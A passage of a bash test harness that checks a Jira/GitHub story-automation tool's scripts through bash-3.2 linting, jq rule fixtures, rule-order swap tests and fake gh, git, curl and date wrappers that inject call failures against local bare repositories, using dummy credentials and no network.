#!/usr/bin/env bash
# check-machine.sh — the story machine (JSW-86, stories-spec.md §17 step 2): repos.sh next, story, advance and
# lease, and the reads under them (jira.sh issue search, comment list), checked four ways:
#
#   1. bash 3.2: no bash-4 construct in the machine's scripts (a lint, always), and with --bash32 this whole
#      check run again inside Docker's bash:3.2 image, where `bash` is 3.2 (macOS's), git, jq and python3 added.
#   2. decide: every fixture in scripts/fixtures/machine/decide.json — a facts document (a base, patched by a
#      jq expression) and the states and actions decide (machine/answer.jq over facts.jq, rules/*.json and eval.jq)
#      must give: one per (state, event) row of both state tables (§6, §9), every stopped code, every partial read,
#      the precedence, and the invariants decide can show; and one per rule: every rule of rules/*.json is chosen by
#      some fixture (JSW-103), the spec's tables are the ones the rules generate (scripts/gen-machine-tables.sh), no
#      fact is null once its read is complete (past the gate), and every adjacent pair of rules is pinned: swapping
#      the two changes some fixture's answer, or decide.json's order_free says why no input tells them apart.
#   3. the contracts: every case of contracts/repos-next.txt and repos-story.txt, printed by the real
#      repos.sh against real git and the stateful fakes of GitHub and Jira (scripts/lib/machine_fakes.py), in a
#      workspace with members, the case's world built step by step as a story really runs.
#   4. scenarios, in a single repo and in a workspace: the audit's bugs (§2) fixed, advance's cuts, the lock
#      and the lease, each partial read reading unknown, a story read costing a constant number of reads per
#      repo whatever its features, record review on both layouts (JSW-87: the stale read right after the write,
#      a look-alike, a push since the review; every case of contracts/record-review.txt read back), and jira.sh's
#      paged reads and keyed creates.
#
# No credentials, no network: dummy Jira credentials, a fake gh and a fake curl on PATH, bare repos in a
# scratch dir reached through url.*.insteadOf.
#
# Usage:  bash scripts/check-machine.sh [--bash32 | --sweep [<name>…]]
# Exit 0 — every check passed. Exit 1 — at least one failed, named on stdout. Exit 2 — an unknown sweep name.

set -u
cd "$(dirname "$0")/.." || exit 1
ROOT=$PWD
P="$ROOT/plugins/jira-sdlc/skills/_shared/scripts/posix"
FAKES="$ROOT/scripts/lib/machine_fakes.py"
FIXTURES="$ROOT/scripts/fixtures/machine"
BASH32=""; [ "${1:-}" = --bash32 ] && BASH32=1
# --sweep [<name>…]: section 9 alone, the failure sweep: every sweep, or those named (feature-next, feature-refresh,
# feature-advance, story-next, story-refresh, land, land-reland, create, land-hold, qa, findings, fixes; JSW-91's
# hold-end, advance-jira, user-merge, user-land: the hold ended by the next landing, advance's Jira reconcile, user.sh;
# cut: repos.sh cut on the machine's answer, JSW-93; ci: a head's checks read from both of GitHub's lists, JSW-178). CI runs them as their own job, one per name; SWEEP_SHARD=k/n
# runs every nth call only (the long sweeps are split across jobs). A name nobody declared exits 2, naming it (JSW-112).
# Every declared case of a name asked for (each named one, or every one) not reached fails the run, naming it, and so
# does a case reached but not declared, or reached twice; a shard counts as having run a case once it reaches its line.
# A sweep whose healthy run counted no call (section 9: no git and no GitHub/Jira call; land --check's: no git call), or
# whose counter recorded no number, fails, naming it. The default run checks validator.yml's machine-sweep matrix has the
# declared names.
# The sweeps' cases (JSW-112), `<name>: <label>`, one per section 9 sweep line, the label as that line passes it: the one
# list. The names are its own (SWEEP_NAMES, which sw_on and --sweep read), and a label names one case of its name.
read -r -d '' SWEEP_CASES <<'CASES'
feature-next: next on a feature (XX-43, approved, behind)
feature-next: next on a refresh feature (XX-82, conflicts with development)
feature-refresh: refresh on a feature (XX-43, members first)
feature-advance: advance on its story (R2: XX-43 refreshed)
story-next: next on a story (refresh, R4)
story-next: story on it
story-next: next on a story (a hand merge pointing app at an unreviewed commit: foreign-commit)
story-refresh: refresh on a story (members first, the pointer recipe)
land: land with R5 (the story refreshed, then landed)
land-reland: land re-landing XX-11 (two parents: the base merged in, each pointer the commit containing both)
create: refresh creating a refresh feature
land-hold: land with R5 under JST_STORY_QA_ON_REFRESH=hold (refreshed, the landing lock held for the story)
land-hold: release-hold (the user's: the hold released, the reason on the story)
land-hold: land of another issue under an expired hold, its story's own landing busy (refused: the ordinary lock, JSW-113)
land-hold: release-hold after a refused one (the releasing line kept, the hold released, then the released line: JSW-113)
hold-end: land of another issue after the held root-only story merged with nothing run after it (the hold ends: item 254)
advance-jira: advance's Jira reconcile (XX-7's PR open, Jira To Do: moved to In Review)
advance-jira: advance's Jira reconcile on a story (cut already, Jira still To Do: the story and its cut feature In Progress)
user-merge: user.sh merge (a single repo, approved: merged, pinned to its head)
user-merge: user.sh merge with a member (the member PR, the lander, the root's PR last)
user-merge: user.sh relink --drop (the link removed in Jira, the dependent's state read after)
user-land: user.sh land in a single repo under hold (R5: refreshed, the landing hold taken: item 251)
user-land: user.sh land in a single repo, QA passed again (the story merged, the hold released)
qa: record qa completing a round (the last plan's result: jsw/qa posted on each head)
qa: record qa override (jsw/qa on each head, the reason on the story)
qa: refresh --qa again (the user's QA again recorded on the story's heads)
findings: record finding (a comment on the story)
findings: dismiss (the user's, on the story)
fixes: fixes (a failed round's fixes feature, its findings taken)
fixes: fixes --part 2 (a later part of a confirmed round, the findings part 1 left)
ci: next with a member open, the workspace's check red and after-land, its own list short (JSW-178)
ci: user.sh merge of the landing PR, its run only in GitHub's plain list (JSW-178)
cut: cut with members, a merged feature (refused)
cut: cut with members, a ready feature (its branch, its worktree, the story's members)
CASES
SWEEP_NAMES=$(printf '%s\n' "$SWEEP_CASES" | sed 's/: .*//' | awk '!seen[$0]++' | paste -sd' ' -)
SWEEP=""; SWEEP_ONLY=""
if [ "${1:-}" = --sweep ]; then
  SWEEP=1; shift
  for x; do
    case " $SWEEP_NAMES " in
      *" $x "*) SWEEP_ONLY="${SWEEP_ONLY:+$SWEEP_ONLY }$x" ;;
      *) echo "check-machine: --sweep: no sweep named '$x' (one of: $SWEEP_NAMES)" >&2; exit 2 ;;
    esac
  done
fi
# The default run's parts (JSW-91 round 3: the default run passed the contracts job's 20 minutes whole, item 221), the one
# list, `<part>: <section>…`: CHECK_MACHINE_ONLY=<part> runs one part alone, and CI's machine-part job runs each part in its
# own job (validator.yml), as the sweeps are split. Every section is gated (`if section <id>`), and the helpers more than
# one section uses are defined before section 3, so a part needs nothing of another; inside a part a section may build on
# the one before it (7b on 7, 10 and 11 on 8), so =<section> (a developer's loop: =14) runs one that needs no other.
# As SWEEP_CASES (JSW-112): a part or section nobody declared exits 2, naming it; a declared section of what was asked for
# that the run didn't reach fails it, naming it, and so does one reached twice, or a gate no part declares; section 1 (in
# every run that has it, CI's included) checks validator.yml's machine-part matrix lists exactly the declared parts.
read -r -d '' MACHINE_PARTS <<'PARTS'
decide: 1 2
contracts: 3 4
lander: 5 5b
refresh: 6 7 7b
failures: 8 10 11 12
qa: 13
user: 14
checks: 15 15b 15c 15d
late: 16 16b 16c 16d 16f 16g
late-each: 16e
PARTS
PART_NAMES=$(printf '%s\n' "$MACHINE_PARTS" | sed 's/: .*//' | paste -sd' ' -)
PART_SECTIONS=$(printf '%s\n' "$MACHINE_PARTS" | sed 's/^[^:]*: //' | paste -sd' ' -)
ONLY_SECTIONS=""
if [ -n "${CHECK_MACHINE_ONLY:-}" ] && [ -z "$SWEEP" ]; then
  x=$CHECK_MACHINE_ONLY
  if printf '%s\n' "$MACHINE_PARTS" | grep -q "^$x: "; then ONLY_SECTIONS=$(printf '%s\n' "$MACHINE_PARTS" | sed -n "s/^$x: //p")
  else case " $PART_SECTIONS " in
    *" $x "*) ONLY_SECTIONS=$x ;;
    *) echo "check-machine: CHECK_MACHINE_ONLY: no part or section named '$x' (parts: $PART_NAMES; sections: $PART_SECTIONS)" >&2; exit 2 ;;
  esac; fi
fi
SECTIONS_SEEN=""; SECTIONS_RAN=""
# section <id> — whether this run runs section <id> (every section is one, of exactly one part)
section() { SECTIONS_SEEN="$SECTIONS_SEEN $1"
  [ -z "$ONLY_SECTIONS" ] || case " $ONLY_SECTIONS " in *" $1 "*) ;; *) return 1 ;; esac
  SECTIONS_RAN="$SECTIONS_RAN $1"; return 0; }
# sections_check — run last: every gate is declared, and every declared section asked for ran exactly once
sections_check() { local s k
  for s in $SECTIONS_SEEN; do case " $PART_SECTIONS " in *" $s "*) ;; *) no "section $s: gated, in no part (add it to MACHINE_PARTS)" ;; esac; done
  for s in ${ONLY_SECTIONS:-$PART_SECTIONS}; do
    k=$(printf '%s\n' $SECTIONS_RAN | grep -cxF "$s")
    case "$k" in 1) ;; 0) no "section $s: declared, never reached (no gate runs it, or it is gone)" ;; *) no "section $s: reached $k times" ;; esac
  done; }

PASS=0; FAIL=0
ok() { PASS=$((PASS+1)); printf '  ok    %s\n' "$1"; }
no() { FAIL=$((FAIL+1)); printf '  FAIL  %s\n' "$1"; }
is() { if [ "$2" = "$3" ]; then ok "$1"; else no "$1"; diff <(printf '%s\n' "$3") <(printf '%s\n' "$2") | sed 's/^/        /'; fi; }
. "$ROOT/scripts/lib/contracts.sh"
dup=$(printf '%s\n' "$SWEEP_CASES" | sort | uniq -d | paste -sd';' -)
[ -z "$dup" ] || no "sweep: SWEEP_CASES declares a case twice (a label names one case of its name): $dup"
dup=$(printf '%s\n' $PART_SECTIONS | sort | uniq -d | paste -sd' ' -)
[ -z "$dup" ] || no "parts: MACHINE_PARTS puts a section in two parts: $dup"
# sw_count <counter file> — a call counter's number: no file is 0 (no call of that kind); a file holding no number
# (a counter that didn't record) prints 0 and returns 1
sw_count() { local c; [ -f "$1" ] || { printf 0; return 0; }; c=$(cat "$1")
  case "$c" in ''|*[!0-9]*) printf 0; return 1 ;; esac; printf '%s' "$c"; }

LAB=$(cd "$(mktemp -d)" && pwd -P)
trap 'rm -rf "$LAB"' EXIT

export HOME="$LAB/home"; mkdir -p "$HOME"
export XDG_CONFIG_HOME="$LAB/xdg" XDG_CACHE_HOME="$LAB/cache"
mkdir -p "$XDG_CACHE_HOME/jira-sdlc"; printf 'cloud-1' > "$XDG_CACHE_HOME/jira-sdlc/example.atlassian.net.cloudid"
export GIT_CONFIG_NOSYSTEM=1
# A run the web app started has JSW_RUN set (the run a record names, and what user.sh refuses in): every case sets its own
unset JSW_RUN
# Fixed dates: every commit (a lander's included) is the same from run to run, so a contract case can show one.
export GIT_AUTHOR_DATE="2026-12-02T00:00:00Z" GIT_COMMITTER_DATE="2026-12-02T00:00:00Z"

if [ -z "$SWEEP" ]; then   # sections 1 and 2 (not with --sweep)
# --- 1. bash 3.2 ---------------------------------------------------------------------------------------------
if section 1; then
# What CI runs of the default run (validator.yml's machine-part job, one per part) is every declared part, and nothing else
is "validator.yml: the machine-part matrix runs the declared parts ($PART_NAMES)" \
  "$(sed -n 's/^ *- {part: \([a-z-]*\)}.*/\1/p' "$ROOT/.github/workflows/validator.yml" | sort | paste -sd' ' -)" \
  "$(printf '%s\n' $PART_NAMES | sort | paste -sd' ' -)"
echo "1. bash 3.2: the machine's scripts use nothing bash 4 added"
MACHINE_SCRIPTS="$P/machine/fetch.sh $P/machine/collect.sh $P/machine/act.sh $P/machine/lock.sh $P/machine/land.sh $P/machine/refresh.sh $P/machine/qa.sh $P/machine/merge.sh $P/user.sh $P/ask_rule.sh $P/jira.sh $ROOT/scripts/check-machine.sh $ROOT/scripts/gen-machine-tables.sh"
for f in $MACHINE_SCRIPTS; do
  # …and one bash 3.2 trap: an empty "$(…)" inside ${…:+…} is dropped there, not passed as "" (JSW-89)
  bad=$(grep -nE 'declare -A|local -A|mapfile|readarray|\$\{[A-Za-z_]+(,,|\^\^|,|\^)\}|\|&|&>>|coproc|local -n|declare -n|\$\{[A-Za-z_]+@[QEPAa]\}|;;&|\$\{[A-Za-z_0-9]+:\+[^}]*"\$\(' "$f" | grep -v '^[0-9]*:[[:space:]]*#' | grep -v 'grep -nE')
  [ -z "$bad" ] && ok "${f#"$ROOT"/}: no bash-4 construct" || no "${f#"$ROOT"/}: $bad"
done
if [ -n "$BASH32" ]; then
  if command -v docker >/dev/null 2>&1; then
    echo "   (running this check again under bash 3.2, in Docker)"
    if docker run --rm -v "$ROOT:/repo:ro" bash:3.2 sh -c \
         'apk add -q git jq python3 >/dev/null 2>&1 && cp -r /repo /work && cd /work && bash --version | head -1 && bash scripts/check-machine.sh' \
         > "${TMPDIR:-/tmp}/check-machine-bash32.out" 2>&1; then
      ok "the whole check passes under $(grep -m1 'GNU bash' "${TMPDIR:-/tmp}/check-machine-bash32.out" | sed 's/.*version \([^ (]*\).*/bash \1/')"
    else
      no "under bash 3.2:"; grep -E '^  FAIL|GNU bash|^check-machine' "${TMPDIR:-/tmp}/check-machine-bash32.out" | sed 's/^/      /'
    fi
  else no "--bash32 needs docker"; fi
fi
fi   # section 1


# --- 2. decide, on its fixtures --------------------------------------------------------------------------------
if section 2; then
echo "2. decide: the fixtures (scripts/fixtures/machine/decide.json)"
n=$(jq '.cases | length' "$FIXTURES/decide.json")
i=0
while [ "$i" -lt "$n" ]; do
  c=$(jq -c ".cases[$i]" "$FIXTURES/decide.json"); i=$((i + 1))
  name=$(printf '%s' "$c" | jq -r .name)
  base=$(printf '%s' "$c" | jq -r .base)
  patch=$(printf '%s' "$c" | jq -r '.patch // "."')
  facts=$(jq -c --arg b "$base" '.bases[$b]' "$FIXTURES/decide.json" | jq -c "$(jq -r .prelude "$FIXTURES/decide.json") $patch" 2>&1) || { no "$name: its patch fails: $facts"; continue; }
  got=$(printf '%s' "$facts" | jq -c -f "$P/machine/answer.jq" --arg view decision 2>&1) || { no "$name: decide fails: $got"; continue; }
  printf '%s\n' "$got" >> "$LAB/answers.jsonl"
  printf '%s\n' "$facts" > "$LAB/case-$i.json"; printf '%s\n' "$name" >> "$LAB/case-names"
  printf '%s' "$c" | jq -c '{at: (.at // ""), expect}' > "$LAB/expect-$i.json"
  want=$(printf '%s' "$c" | jq -c .expect)
  # Each expected field, read where the case says: the issue's answer, or (at:) a feature's in the story read.
  # one answer to compare: a patch that yields several documents (or none) is a broken case, never a pass
  [ "$(printf '%s\n' "$got" | grep -c .)" = 1 ] || { no "$name — its patch makes $(printf '%s\n' "$got" | grep -c .) answers, not one"; continue; }
  diffs=$(jq -rn --argjson g "$got" --argjson w "$want" --arg at "$(printf '%s' "$c" | jq -r '.at // ""')" '
    (if $at == "" then $g elif $at == "story" then $g.story_read else ($g.story_read.features[] | select(.key == $at)) end) as $x
    | $w | to_entries[] | select(($x[.key] | tostring) != (.value | tostring)) | "\(.key): want \(.value), got \($x[.key])"') \
    || { no "$name — its answer can't be compared (jq failed)"; continue; }
  [ -z "$diffs" ] && ok "$name" || no "$name — $(printf '%s' "$diffs" | paste -sd';' -)"
done
# Invariant 10: nothing moves an issue to Done — no answer to any fixture has a Done action.
dones=$(jq -r '.. | objects | .action? // empty' "$LAB/answers.jsonl" | grep -ci 'done')
[ "$dones" = 0 ] && ok "invariant 10: no answer to the $n fixtures has a Done action" || no "invariant 10: $dones Done actions"

# --- 2b. one fixture per rule, checked complete -----------------------------------------------------------------
# A rule no fixture chooses is a rule whose place in its list no test pins: the answer's path (the rules that made it,
# through each `use`, for the issue and for every feature in a story's read) over all the fixtures must name them all.
echo "2b. every rule is chosen by at least one fixture"
i=0; : > "$LAB/chosen"
while [ "$i" -lt "$n" ]; do
  i=$((i + 1)); f="$LAB/case-$i.json"; [ -f "$f" ] || continue
  jq -r -f "$P/machine/answer.jq" --arg view rules "$f" >> "$LAB/chosen" 2>/dev/null || no "$(sed -n "${i}p" "$LAB/case-names"): the rules view fails"
done
for r in "$P"/machine/rules/*.json; do
  jq -r '.id as $f | .lists[] as $l | $l.rules[] | "\($f)/\($l.id)/\(.id)"' "$r"
done > "$LAB/declared" 2>/dev/null
[ -s "$LAB/declared" ] || no "no rules declared in machine/rules/*.json"
unchosen=$(sort -u "$LAB/chosen" | comm -13 - <(sort -u "$LAB/declared"))
[ -s "$LAB/declared" ] && [ -z "$unchosen" ] && ok "every one of the $(wc -l < "$LAB/declared" | tr -d ' ') rules is chosen by a fixture" \
  || { [ -s "$LAB/declared" ] && no "chosen by no fixture: $(printf '%s' "$unchosen" | paste -sd' ' -)"; }
# one source: stories-spec.md's state tables are the ones the rules generate
tables=$(bash "$ROOT/scripts/gen-machine-tables.sh" --check 2>&1) && ok "stories-spec.md's state and rule tables are the rules' (gen-machine-tables.sh)" \
  || no "stories-spec.md's tables: $tables"

# --- 2c. no unknown past the gate --------------------------------------------------------------------------------
# The unknown policy (stories-spec §10): a read is complete or unknown, and the gate rule (read.complete) says which.
# Past it every fact is true or false: a null one would make a rule read unknown on a complete read (JSW-103 review).
echo "2c. no fact is unknown once its scope's read is complete"
# nulls_of <machine dir> <out> — the nulls view on every fixture, one `<case>: <null>` line each into <out>
nulls_of() {
  local i=0 f
  : > "$2"
  while [ "$i" -lt "$n" ]; do
    i=$((i + 1)); f="$LAB/case-$i.json"; [ -f "$f" ] || continue
    # the view's own exit first (never lost in a pipe): a view that fails reports its error, and 2c fails
    jq -r -f "$1/answer.jq" --arg view nulls "$f" > "$LAB/null.one" 2>&1 || { sed -n "${i}p" "$LAB/case-names" | cat - "$LAB/null.one" > "$2"; return 1; }
    sed "s|^|$(sed -n "${i}p" "$LAB/case-names" | sed 's/[&|]/\\&/g'): |" "$LAB/null.one" >> "$2"
  done
}
if ! nulls_of "$P/machine" "$LAB/nulls"; then no "the nulls view fails: $(head -3 "$LAB/nulls" | paste -sd';' -)"
elif [ -s "$LAB/nulls" ]; then no "a fact null past the gate: $(sort -u "$LAB/nulls" | head -5 | paste -sd';' -)"
else ok "no fact is null past the gate, in any scope of the $n fixtures"; fi
# The check checks: a nulls view that fails is a failure, never an empty list (JSW-103 review 2).
rm -rf "$LAB/planted"; cp -R "$P/machine" "$LAB/planted"
sed 's/elif $view == "nulls" then /elif $view == "nulls" then error("planted") | /' "$P/machine/answer.jq" > "$LAB/planted/answer.jq"
if ! grep -q 'error("planted")' "$LAB/planted/answer.jq"; then no "2c's self-test: couldn't plant an error in the nulls view"
elif nulls_of "$LAB/planted" "$LAB/planted.out"; then no "2c passes when the nulls view fails (an error planted in it)"
else ok "2c fails when the nulls view fails (an error planted in it)"; fi

# --- 2d. the rules' order is pinned ------------------------------------------------------------------------------
# A list's order is behaviour: swapping two adjacent rules must fail some fixture's expect (what the fixtures pin, not
# merely some field of an answer), unless the pair is listed in decide.json's order_free
# (`<declaration>/<list>/<rule>|<rule>`) with the reason no input tells them apart, and then no answer may change.
echo "2d. swapping any two adjacent rules fails some fixture's expect (or the pair is order-free, with its reason)"
i=0; : > "$LAB/fixtures.ndjson"; : > "$LAB/expects.ndjson"
while [ "$i" -lt "$n" ]; do i=$((i + 1)); [ -f "$LAB/case-$i.json" ] && cat "$LAB/case-$i.json" >> "$LAB/fixtures.ndjson" && cat "$LAB/expect-$i.json" >> "$LAB/expects.ndjson"; done
# broken <answers> — how many fixtures' expect fields the answers fail (the same reading as section 2's)
broken() {
  jq -n --slurpfile e "$LAB/expects.ndjson" --slurpfile a "$1" '
    [range(0; $e | length) as $i | $e[$i] as $c | $a[$i] as $g
     | (if $c.at == "" then $g elif $c.at == "story" then $g.story_read
        else ([$g.story_read.features[]? | select(.key == $c.at)] | first) end) as $x
     | select([$c.expect | to_entries[] | select(($x[.key] | tostring) != (.value | tostring))] | length > 0)] | length'
}
jq -c -f "$P/machine/answer.jq" --arg view decision "$LAB/fixtures.ndjson" > "$LAB/order-base" 2>&1
rm -rf "$LAB/swap"; cp -R "$P/machine" "$LAB/swap"
jq -r '.order_free // {} | keys[]' "$FIXTURES/decide.json" | sort > "$LAB/order-free"
pinned=0; free=0; ofail=$FAIL; : > "$LAB/order-seen"
for r in "$P"/machine/rules/*.json; do
  rf="$LAB/swap/rules/$(basename "$r")"
  decl=$(jq -r .id "$r")
  jq -r '.lists | to_entries[] | .key as $li | .value as $l | range(0; ($l.rules | length) - 1) as $i
         | "\($li) \($i) \($l.id) \($l.rules[$i].id)|\($l.rules[$i + 1].id)"' "$r" > "$LAB/pairs"
  while read -r li ri lid pair; do
    name="$decl/$lid/$pair"; printf '%s\n' "$name" >> "$LAB/order-seen"
    jq --argjson l "$li" --argjson i "$ri" '.lists[$l].rules |= (.[0:$i] + [.[$i + 1], .[$i]] + .[$i + 2:])' "$r" > "$rf"
    jq -c -f "$LAB/swap/answer.jq" --arg view decision "$LAB/fixtures.ndjson" > "$LAB/order-swapped" 2>&1
    if cmp -s "$LAB/order-swapped" "$LAB/order-base"; then changed=""; else changed=1; fi
    nb=$(broken "$LAB/order-swapped" 2>/dev/null || echo error)
    listed=""; grep -qxF "$name" "$LAB/order-free" && listed=1
    if [ -n "$listed" ]; then
      [ -n "$changed" ] && no "$name: listed order-free, but swapping it changes a fixture's answer" || free=$((free + 1))
    elif [ "$nb" = error ]; then no "$name: swapped, the answers can't be read: $(head -c 200 "$LAB/order-swapped")"
    elif [ "$nb" -gt 0 ]; then pinned=$((pinned + 1))
    elif [ -n "$changed" ]; then no "$name: swapping them changes an answer, but no fixture's expect (add the field that tells them apart)"
    else no "$name: swapping them changes no fixture's answer (a fixture that tells them apart, or order_free with the reason)"; fi
  done < "$LAB/pairs"
  cp "$r" "$rf"
done
stale=$(sort -u "$LAB/order-seen" | comm -13 - "$LAB/order-free")
[ -z "$stale" ] || no "order_free names pairs that aren't adjacent rules: $(printf '%s' "$stale" | paste -sd' ' -)"
[ "$FAIL" = "$ofail" ] && ok "every adjacent pair: $pinned pinned by a fixture's expect, $free order-free (decide.json order_free)"

fi   # section 2
fi   # sections 1 and 2

# --- the fakes and the worlds ------------------------------------------------------------------------------------
BIN="$LAB/bin"; mkdir -p "$BIN"
# late.sh, read by both stand-ins, gh and git: a call whose answer doesn't come (JSW-179). $FAKE_STATE/late holds lines
# `<how>|<times>|<glob over "gh <args> " or "git <args> ">` (`net`: any call that goes to GitHub), the first that matches answering that many calls: done (it is
# done, and unanswered: exit 124 with no word, as `timeout` ends a call at its limit), lost (not done, unanswered), later
# (unanswered, and done only once the harness says late_now), 502 and done502 (a gateway's error: not done, or done all the
# same), refused (GitHub's own no: not done), said (not done, exit 1, in the words of $FAKE_STATE/late.says), killed (not
# done, the call ended by a signal, no word), meanwhile (not done, unanswered, and $FAKE_STATE/meanwhile, a script, has run),
# before (as ever, once $FAKE_STATE/meanwhile has run: what a person did between the read and this call), blank (exit 0, and nothing answered), pass (as ever: what a later line waits for). No real waiting anywhere. Each is noted in late.log.
cat > "$BIN/late.sh" <<'LATE'
if [ -s "${FAKE_STATE:-/nonexistent}/late" ] && [ "${1:-}" != --git-dir ] && [ -z "${FAKE_OWN:-}" ]; then   # not the fakes' own git
  hit=""; : > "$FAKE_STATE/late.new"; net="no call to GitHub"
  case "$WHO $* " in "gh "*|*" fetch "*|*" push "*|*" ls-remote "*) net=net ;; esac
  while IFS='|' read -r how times glob; do
    if [ -z "$hit" ]; then case "$WHO $* " in $glob) hit=$how ;; esac; [ "$glob" != "$net" ] || hit=$how; [ -z "$hit" ] || times=$((times - 1)); fi
    [ "$times" -le 0 ] || printf '%s|%s|%s\n' "$how" "$times" "$glob" >> "$FAKE_STATE/late.new"
  done < "$FAKE_STATE/late"
  mv "$FAKE_STATE/late.new" "$FAKE_STATE/late"
  [ -z "$hit" ] || echo "$hit $WHO $*" >> "$FAKE_STATE/late.log"
  case "$hit" in
    done|done502) $REAL "$@" >/dev/null 2>&1 ;;
    later) { printf "cd '%s' && GH_TOKEN='%s' %s" "$PWD" "${GH_TOKEN:-}" "$REAL"
             for a in "$@"; do printf " '%s'" "$(printf '%s' "$a" | sed "s/'/'\\\\''/g")"; done; echo; } >> "$FAKE_STATE/later" ;;
    meanwhile|before) bash "$FAKE_STATE/meanwhile" >/dev/null 2>&1 ;;
  esac
  case "$hit" in
    done|lost|later|meanwhile) exit 124 ;;
    said) cat "$FAKE_STATE/late.says" >&2; exit 1 ;;
    killed) exit 137 ;;
    *502) echo "HTTP 502: 502 Bad Gateway (https://api.github.com/graphql)" >&2; exit 1 ;;
    refused) echo "gh: Resource not accessible by personal access token (HTTP 403)" >&2; exit 1 ;;
    blank) exit 0 ;;
  esac
fi
LATE
printf '#!/bin/sh\nWHO=gh REAL="python3 %s gh"\n. "%s/late.sh"\nexec $REAL "$@"\n' "$FAKES" "$BIN" > "$BIN/gh"
printf '#!/bin/sh\nexec python3 %s curl "$@"\n' "$FAKES" > "$BIN/curl"
# git, logging each fetch (the reads a story costs), then the real one. A read that fails must never read as an answer
# (JSW-104), so calls can be made to fail as git does (128, a fatal line): FAKE_GIT_FAIL, a glob over " <args> ", fails
# those it matches; FAKE_GIT_NTH=<n> fails the nth call, counted in $FAKE_GIT_DIR/n (each call traced to
# $FAKE_GIT_DIR/trace, and $FAKE_GIT_DIR/failed written when one was failed). FAKE_GIT_MERGED=<n> fails the fetches made
# once "GitHub" has merged n PRs (item 1018: the read after a merge), the first FAKE_GIT_TIMES of them (unset: every one),
# saying FAKE_GIT_SAYS.
REALGIT=$(command -v git)
cat > "$BIN/git" <<GIT
#!/bin/sh
case " \$* " in *" fetch "*) [ -n "\${FAKE_STATE:-}" ] && echo "git fetch \$*" >> "\$FAKE_STATE/calls.log" ;; esac
WHO=git REAL=$REALGIT
. "$BIN/late.sh"
[ -n "\${FAKE_GIT_FAIL:-}" ] && case " \$* " in \$FAKE_GIT_FAIL) echo "fatal: injected" >&2; exit 128 ;; esac
if [ -n "\${FAKE_GIT_NTH:-}" ] && [ "\$1" != --git-dir ]; then   # not the fakes' own reads of "GitHub"'s repos
  n=\$(( \$(cat "\$FAKE_GIT_DIR/n" 2>/dev/null || echo 0) + 1 )); echo "\$n" > "\$FAKE_GIT_DIR/n"; echo "\$n \$*" >> "\$FAKE_GIT_DIR/trace"
  [ "\$n" = "\$FAKE_GIT_NTH" ] && { echo "\$n \$*" > "\$FAKE_GIT_DIR/failed"; echo "fatal: injected" >&2; exit 128; }
fi
[ -n "\${FAKE_GIT_MERGED:-}" ] && case " \$* " in *" fetch "*)
  n=\$(python3 -c "import json; print(len(json.load(open('\$FAKE_STATE/gh.json')).get('merges', [])))")
  t=\$(cat "\$FAKE_STATE/fetch-failed" 2>/dev/null || echo 0)
  [ "\$n" -ge "\$FAKE_GIT_MERGED" ] && [ "\$t" -lt "\${FAKE_GIT_TIMES:-999}" ] && {
    echo \$((t + 1)) > "\$FAKE_STATE/fetch-failed"; echo "\${FAKE_GIT_SAYS:-fatal: injected}" >&2; exit 1; } ;;
esac
exec $REALGIT "\$@"
GIT
# date: FAKE_NOW=<epoch> stops the clock the lock reads (`date +%s`), so a read sweep over a refusal that names a lock's
# age answers the same each time (JSW-113); unset, the real one.
REALDATE=$(command -v date)
cat > "$BIN/date" <<DATE
#!/bin/sh
[ -n "\${FAKE_NOW:-}" ] && [ "\$*" = "+%s" ] && { echo "\$FAKE_NOW"; exit 0; }
exec $REALDATE "\$@"
DATE
chmod +x "$BIN/gh" "$BIN/curl" "$BIN/git" "$BIN/date"
export PATH="$BIN:$PATH"
CREDS='JIRA_ASSIGNER_EMAIL=a@example.invalid\nJIRA_ASSIGNER_TOKEN=fake\nJIRA_EXECUTOR_EMAIL=e@example.invalid\nJIRA_EXECUTOR_TOKEN=fake\nJIRA_REVIEWER_EMAIL=r@example.invalid\nJIRA_REVIEWER_TOKEN=fake\nGITHUB_PAT_TOKEN=fake-token\n'

ctl() { python3 "$FAKES" ctl "$@"; }
sha40() { printf '%-40s' "$1" | tr ' ' 0; }   # a fake 40-hex head from its first digits

# use <world> — every later command acts in that world: its git config, its fakes' state, its checkout.
use() { W="$LAB/$1"; MAIN="$W/main"; WT="$W/wt"; R="$W/remotes"
        export GIT_CONFIG_GLOBAL="$W/gitconfig" FAKE_STATE="$W/fake"; }

# mkworld <world> [members…] — a project on GitHub owner acme: bare repos, the main checkout, .jst/.
mkworld() {
  local name="$1" m; shift
  use "$name"; mkdir -p "$R" "$WT" "$FAKE_STATE"
  { printf '[user]\n\temail = t@t\n\tname = t\n[init]\n\tdefaultBranch = development\n[protocol "file"]\n\tallow = always\n'
    for m in parent "$@"; do printf '[url "%s/%s.git"]\n\tinsteadOf = git@github.com:acme/%s.git\n' "$R" "$m" "$m"; done; } > "$GIT_CONFIG_GLOBAL"
  for m in parent "$@"; do
    git init -q "$W/seed-$m"; echo x > "$W/seed-$m/README.md"; mkdir -p "$W/seed-$m/core"; echo base > "$W/seed-$m/core/models.py"
    # Each repo's stack.d/stack.conf (JSW-148, JSW-151): the one source of its base and production branch, and the
    # workspace's members (set below, in the main checkout).
    mkdir -p "$W/seed-$m/stack.d"
    printf 'MEMBERS=none\nBASE_BRANCH=development\nPRODUCTION_BRANCH=main\nRELEASE_BUMP=minor\nRELEASE_MEMBERS=none\n' > "$W/seed-$m/stack.d/stack.conf"
    git -C "$W/seed-$m" add -A; git -C "$W/seed-$m" commit -qm init
    git clone -q --bare "$W/seed-$m" "$R/$m.git"; rm -rf "$W/seed-$m"
    ctl repo "acme/$m" "$R/$m.git"
  done
  git clone -q git@github.com:acme/parent.git "$MAIN"
  mkdir -p "$MAIN/.jst"
  # The scratch path goes into the local env only: the committed files (and so every commit) are the same each run.
  printf 'PROJECT_KEY=XX\nJIRA_ACCOUNT_URL=example.atlassian.net\n' > "$MAIN/.jst/jira-sdlc-tools.env"
  [ $# -eq 0 ] || sed -i "s|^MEMBERS=.*|MEMBERS=$*|" "$MAIN/stack.d/stack.conf"
  printf 'jira-sdlc-tools.local.env\n' > "$MAIN/.jst/.gitignore"
  printf '%bWORKTREES_DIR=%s\n' "$CREDS" "$WT" > "$MAIN/.jst/jira-sdlc-tools.local.env"
  for m in "$@"; do git -C "$MAIN" submodule add -q -b development "git@github.com:acme/$m.git" "$m"; done
  git -C "$MAIN" add -A; git -C "$MAIN" commit -qm "the project"; git -C "$MAIN" push -q origin development
}
setenv() { # setenv <KEY> <value> — a plain key in the main checkout's local env (it overrides the team file)
